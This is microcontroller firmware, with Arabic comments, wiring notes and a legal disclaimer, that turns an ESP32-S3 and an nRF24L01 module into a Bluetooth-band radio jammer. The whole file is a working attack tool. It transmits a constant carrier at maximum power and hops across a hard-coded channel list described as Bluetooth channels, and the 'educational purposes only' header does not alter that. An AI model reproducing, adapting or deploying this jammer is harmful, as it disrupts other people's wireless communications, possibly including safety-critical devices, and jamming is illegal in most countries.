/*
 * WARNING: Jamming is illegal in most countries. 
 * This code is for educational purposes only. 
 * Do not use this code for illegal activities. 
 * Unauthorized jamming can result in severe penalties, including fines and imprisonment.
 * For more information on regulations, refer to local laws and telecommunications authorities.
 * DISCLAIMER: The author does not take responsibility for any illegal or harmful use of this code.
 */
 
 /*
 nrf24   esp32-S3
 1 (VCC)	3.3V
 2 (GND)	GND
 3 (CE)     4
 4 (CSN)    5
 5 (MOSI)  11
 6 (SCK)   12
 7 (MISO)  13
 */

#include <SPI.h>
#include "RF24.h"

// تعريف دبابيس SPI الخاصة بـ ESP32-S3
#define SCK_PIN  12
#define MISO_PIN 13
#define MOSI_PIN 11
#define CSN_PIN  5
#define CE_PIN   4

// تهيئة الراديو مع تمرير دبابيس CE و CSN
RF24 radio(CE_PIN, CSN_PIN);

// قنوات البلوتوث (يتم القفز بينها)
byte hopping_channel[] = { 32, 34, 46, 48, 50, 52, 0, 1, 2, 4, 6, 8, 22, 24, 26, 28, 30, 74, 76, 78, 80, 82, 84, 86 };
byte ptr_hop = 0;

void setup(void) {
  Serial.begin(115200);
  delay(2000); // انتظار بسيط
  
  // الخطوة الأهم: تهيئة SPI بدبابيس ESP32-S3
  SPI.begin(SCK_PIN, MISO_PIN, MOSI_PIN, CSN_PIN);
  
  RF();
}

void RF() {
  if (!radio.begin()) {
    Serial.println("فشل الاتصال بوحدة NRF24! تحقق من التوصيلات.");
    while (1) {}
  }
  
  // تشغيل التشويش المستمر على أقصى طاقة
  radio.startConstCarrier(RF24_PA_MAX, 45);
  radio.setDataRate(RF24_2MBPS);
  Serial.println("بدأ التشويش...");
}

void loop(void) {
  ptr_hop++;
  if (ptr_hop >= sizeof(hopping_channel)) ptr_hop = 0;  
  radio.setChannel(hopping_channel[ptr_hop]);
  
  // تأخير بسيط لضمان استقرار الراديو
  delay(1); 
}
